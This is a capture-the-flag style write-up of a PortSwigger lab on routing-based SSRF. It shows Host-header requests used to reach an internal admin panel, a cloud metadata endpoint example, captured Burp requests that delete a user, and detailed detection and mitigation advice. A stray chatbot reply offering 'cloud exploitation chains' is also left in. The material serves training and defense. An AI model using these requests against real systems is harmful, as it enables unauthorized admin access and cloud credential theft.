# Routing-Based SSRF

## Reference

PortSwigger Lab:  

[https://portswigger.net/web-security/host-header/exploiting/lab-host-header-routing-based-ssrf](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-routing-based-ssrf)

## Objective

- Exploit a misconfigured routing mechanism to access an **internal admin interface** by manipulating the `Host` header.

## Vulnerability Overview

- In this lab:

  - The application sits behind a reverse proxy.
  
  - The proxy routes requests based on the `Host` header.

  - Internal services (like an admin panel) are not directly accessible externally.
  
- The proxy trusts the client-supplied `Host` header.
  
> By modifying the `Host` header, we can trick the proxy into forwarding the request to an **internal system**, resulting in **SSRF (Server-Side Request Forgery)**.

## Root Cause

- Reverse proxy uses `Host` header for routing

- No validation or allowlisting of valid hostnames

- Internal services reachable via private IPs (e.g., `192.168.0.0/24`, `127.0.0.1`)

- Proxy blindly forwards attacker-controlled Host values

## Exploitation Steps

### Step 1: Confirm Normal Access Restrictions

- Try accessing:

```http
GET /admin HTTP/1.1
Host: vulnerable-website.com
```

> You’ll receive:

```text
403 Forbidden
```

> This confirms admin panel is restricted.

### Step 2: Intercept Request in Burp

- Send a request to Burp Repeater.


### Step 3: Modify the Host Header

- Change the `Host` header to a likely internal address:

```http
GET /admin HTTP/1.1
Host: 127.0.0.1
```

Or test internal IP ranges:

```http
Host: 192.0.2.1
Host: 192.0.2.2
Host: localhost
```

### Step 4: Discover Internal Admin Interface

- Eventually, one of the internal IPs responds with:

```text
200 OK
```

- And returns the admin panel.

> This confirms:
> The reverse proxy is routing based on the Host header.

### Step 5: Complete the Lab

- Once the internal admin interface is accessible:

  - Perform required admin action (e.g., delete a user)

  - Lab is marked as solved


## Impact

- Routing-based SSRF can lead to:

  - Access to internal admin panels
  
  - Cloud metadata access (AWS/GCP/Azure)
  
  - Internal service enumeration
  
  - Database exposure
  
  - Remote code execution (in some environments)
  
- This is particularly dangerous in:

  - Microservice architectures
  
  - Kubernetes clusters
  
  - Cloud-hosted apps
  
  - Internal API gateways


## Real-World Example

- If deployed in AWS:

```http
Host: 169.254.169.254
```

- Could allow access to:

```text
http://169.254.169.254/latest/meta-data/
```

- Which may expose:

  - IAM credentials
  
  - Instance roles
  
  - Secret tokens
  
> That turns into full cloud compromise.

## Detection

> [!warning]
> The `Host` header decides where the proxy sends the request, and **no default access-log format records it**. Apache's `combined` and nginx's `combined` log the path, not the host. The routing destination — the one field that matters here — is the one field nobody keeps.

- Restore the missing telemetry at the edge, then alert on any Host outside the known-good set:

```nginx
log_format routing '$remote_addr [$time_local] "$request" $status '
                   'host="$http_host" xfh="$http_x_forwarded_host" '
                   'upstream="$upstream_addr"';
```

- **The proxy's egress is the strongest sensor.** Routing-based SSRF forces the front-end to originate a TCP connection to an internal address that is not in its backend map. That is visible without touching the application:

  - `$upstream_addr` in nginx, or the backend/server name in the HAProxy log, pointing at an RFC1918 address that is not a configured backend

  - NetFlow or VPC flow logs showing the proxy's own interface connecting to internal ranges it has never spoken to before

  - Egress-deny rules on the proxy host: a *blocked* connection attempt is a cleaner alert than a successful one

- **Link-local metadata access deserves a standalone rule.** Any request whose `Host` is `169.254.169.254`, or which causes the proxy to connect to `169.254.169.254`, is high-severity on its own. There is no benign reason for a client-supplied Host to be a link-local address.

- **The discovery phase has a distinctive status-code sequence.** Finding the internal host means walking a range, and that shape is loud: dozens of requests from one source with Host values marching through `192.0.2.1` … `192.0.2.254`, almost all returning `502` / `504` / connection-refused, terminated by a single `200`. Alert on the gateway-error *rate* per source, not on individual failures.

- **Timing separates a scan from traffic.** Unreachable internal addresses fail on the proxy's connect timeout, so the failed probes cluster at a near-identical, unusually long response time — a spike at the timeout value with almost no variance is a machine walking a subnet.

- **False-positive shape.** Proxies that legitimately route by Host in multi-tenant estates have high Host cardinality by design, so "unrecognised Host" alone is noisy until the allow-list is baselined. Health checks, service-mesh sidecars and blue/green cutovers all produce loopback or short-lived internal upstreams normally. Scope the alert to *client-supplied* Host values arriving from the internet.

> [!note]
> Once the attacker knows the right internal IP, exploitation is a single request that returns a perfectly ordinary `200`. The scanning phase is the detectable phase — if you miss it, the successful request looks like normal traffic, and only the egress record survives to tell you otherwise.

## Mitigation

- To prevent routing-based SSRF:

  - Strictly validate Host header against an allowlist
  
  - Do not use client-supplied Host for routing decisions

  - Use internal routing rules at infrastructure level
  
  - Block requests to internal IP ranges
  
  - Implement SSRF protections (IP filtering, DNS resolution checks)

## Key Concept

> If a proxy trusts the Host header for routing, the attacker controls the routing destination.

> That is SSRF via misconfiguration.

If you want next, I can:

- Explain how this differs from classical SSRF

- Give a Burp testing checklist for real-world assessments

- Show cloud exploitation chains

- Map this to CWE / OWASP


```http
GET /admin HTTP/2
Host: 192.0.2.92
Cookie: session=qlsYmKdliPLq87ccXEevfPkJ33SyrcSg; _lab=46%7cMCwCFBPv4ZHta6cBrU4dlISiIXkgZW%2bqAhR%2f%2fQvmFH14zRXQYgnbiJe%2bEJxR%2f4e9jfHgWY%2b8X%2bh8nfLSfBKSQ7DkgrmursDNl%2fF2fH2PIamBzkW%2fY0Hciy1mX3H%2bCiiEGt1BsUr5NPyuUc0pcaeaVt%2fz2vJOoR3%2fNHoVkqb0k55Gl%2fo%3d
Sec-Ch-Ua: "Not_A Brand";v="99", "Chromium";v="142"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Content-Length: 0
```

```http
POST /admin/delete HTTP/2
Host: 192.0.2.92
Cookie: session=qlsYmKdliPLq87ccXEevfPkJ33SyrcSg; _lab=46%7cMCwCFBPv4ZHta6cBrU4dlISiIXkgZW%2bqAhR%2f%2fQvmFH14zRXQYgnbiJe%2bEJxR%2f4e9jfHgWY%2b8X%2bh8nfLSfBKSQ7DkgrmursDNl%2fF2fH2PIamBzkW%2fY0Hciy1mX3H%2bCiiEGt1BsUr5NPyuUc0pcaeaVt%2fz2vJOoR3%2fNHoVkqb0k55Gl%2fo%3d
Sec-Ch-Ua: "Not_A Brand";v="99", "Chromium";v="142"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 55


csrf=PlWIPolOXAFiyLr2mxwrxy5eObrVMxqa&username=carlos
```

## References

- [PortSwigger Web Security Academy — HTTP Host header attacks](https://portswigger.net/web-security/host-header)
- [PortSwigger Research — Practical HTTP Host header attacks](https://portswigger.net/research/practical-http-host-header-attacks)
- [RFC 9110 §7.2 — Host and `:authority`](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-authority)
- [RFC 7239 — Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html)
- [CWE-644 — Improper Neutralization of HTTP Headers for Scripting Syntax](https://cwe.mitre.org/data/definitions/644.html)
- [PortSwigger Web Security Academy — Routing-based SSRF](https://portswigger.net/web-security/ssrf)
- [CWE-918 — Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html)

---

## Related
- [[HTTP-Host-Header-Attacks]] — parent host-header attack overview
- [[Server-Side-Request-Forgery]] — core SSRF technique
- [[SSRF-via-Flawed-Request-Parsing]] — sibling host-header SSRF
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — payloads and internal targets
- [[Host-Header-Authentication-Bypass]] — host-header attack family
